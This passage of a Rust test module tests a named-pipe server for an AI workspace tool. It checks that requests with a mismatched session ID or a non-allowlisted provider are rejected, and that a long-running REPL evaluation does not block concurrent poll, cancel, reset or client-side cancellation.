                "server wire parser accepted bypass script: {attack}"
            );
        }
    }

    #[test]
    fn exec_start_enforces_provider_allowlist_and_matching_session_id() {
        let other_id = "abcdef01-2345-4abc-8def-1234567890ab";
        let mismatch = PipeCommand::ExecStart {
            source: crate::ai_workspace::ExecSource::Cli,
            session_id: Some(other_id.into()),
            project_id: None,
            provider: Some("openai-codex".into()),
            model: None,
            prompt: "질문".into(),
            permission_mode: "read-only".into(),
        };
        assert!(encode_pipe_command(&mismatch, ID).is_err());
        let wire_mismatch = format!(
            r#"exec_start {ID} {{"session_id":"{other_id}","prompt":"질문","permission_mode":"read-only"}}"#
        );
        assert!(parse_wire_request(wire_mismatch.as_bytes()).is_none());

        let bad_provider = format!(
            r#"exec_start {ID} {{"provider":"arbitrary:provider","prompt":"질문","permission_mode":"read-only"}}"#
        );
        assert!(parse_wire_request(bad_provider.as_bytes()).is_none());
    }

    #[test]
    fn long_running_repl_eval_does_not_block_concurrent_exec_poll_cancel_or_repl_reset() {
        let profile = std::env::temp_dir().join(format!("naru-pipe-concurrent-{}", Uuid::new_v4()));
        std::fs::create_dir(&profile).unwrap();

        let (entered_tx, entered_rx) = std::sync::mpsc::channel::<()>();
        let release = Arc::new(AtomicBool::new(false));
        let release_worker = Arc::clone(&release);
        let entered_mtx = Arc::new(Mutex::new(Some(entered_tx)));

        let server = serve_with_dev(
            &profile,
            |_, _| Ok(()),
            move |cmd, id| match cmd {
                PipeCommand::ReplEval {
                    profile_id,
                    binding_id,
                    ..
                } => {
                    if let Some(tx) = entered_mtx.lock().unwrap().take() {
                        let _ = tx.send(());
                    }
                    let wait_until = Instant::now() + Duration::from_secs(5);
                    while !release_worker.load(Ordering::Acquire) && Instant::now() < wait_until {
                        thread::sleep(Duration::from_millis(10));
                    }
                    Ok(PipeReply::ReplEvaluated(ReplEvalReply {
                        ok: true,
                        binding_id: binding_id.unwrap_or_else(|| id.to_owned()),
                        profile_id,
                        context_reset: false,
                        stdout: String::new(),
                        value: Some(json!(99)),
                        artifacts: Vec::new(),
                        error: None,
                        timed_out: false,
                    }))
                }
                PipeCommand::ExecPoll { after_seq, .. } => Ok(PipeReply::ExecPolled(
                    ExecPollReply {
                        events: vec![json!({"event":"delta","seq":after_seq + 1,"text":"동시"})],
                        done: true,
                    },
                )),
                PipeCommand::ExecCancel { .. } => Ok(PipeReply::ExecCancelled),
                PipeCommand::ReplReset {
                    profile_id,
                    binding_id,
                } => Ok(PipeReply::ReplResetDone(ReplResetReply {
                    binding_id,
                    profile_id,
                    context_reset: true,
                })),
                _ => Err("unexpected".into()),
            },
        )
        .unwrap();

        let bg_profile = profile.clone();
        let slow_repl = thread::spawn(move || {
            request_repl_eval(
                &bg_profile,
                ID,
                PipeCommand::ReplEval {
                    profile_id: "default".into(),
                    binding_id: Some("bind_slow".into()),
                    script: "1 + 1".into(),
                    timeout_ms: 10_000,
                    reset_context: false,
                },
                || panic!("server running"),
            )
        });

        entered_rx.recv_timeout(Duration::from_secs(3)).unwrap();

        // While `ReplEval` is actively running on worker 0, `ExecPoll`, `ExecCancel`, and `ReplReset`
        // succeed immediately on sibling pipe instances without `BUSY` or timeout!
        let poll_reply = request_exec_poll(
            &profile,
            ID,
            "run_live",
            0,
            Instant::now() + Duration::from_secs(2),
        )
        .unwrap();
        assert!(poll_reply.done);
        request_exec_cancel(&profile, ID, Some("run_live")).unwrap();
        let reset_reply =
            request_repl_reset(&profile, ID, "default", Some("bind_slow")).unwrap();
        assert!(reset_reply.context_reset);

        // Also verify client-side `cancel_flag` aborts an in-flight `ReplEval` immediately.
        let cancel_flag = Arc::new(AtomicBool::new(false));
        let flag_trigger = Arc::clone(&cancel_flag);
        let cancel_profile = profile.clone();
        let canceller = thread::spawn(move || {
            thread::sleep(Duration::from_millis(60));
            flag_trigger.store(true, Ordering::Release);
        });
        let cancelled_res = request_repl_eval_interruptible(
            &cancel_profile,
            ID,
            PipeCommand::ReplEval {
                profile_id: "default".into(),
                binding_id: Some("bind_cancel".into()),
                script: "2 + 2".into(),
                timeout_ms: 10_000,
                reset_context: false,
            },
            Some(&cancel_flag),
            || panic!("server running"),
        );
        canceller.join().unwrap();
        assert_eq!(cancelled_res, Err(PipeRequestError::Cancelled));

        release.store(true, Ordering::Release);
        let slow_res = slow_repl.join().unwrap().unwrap();
        assert_eq!(slow_res.value, Some(json!(99)));

        drop(server);
        std::fs::remove_dir(&profile).unwrap();
    }
}
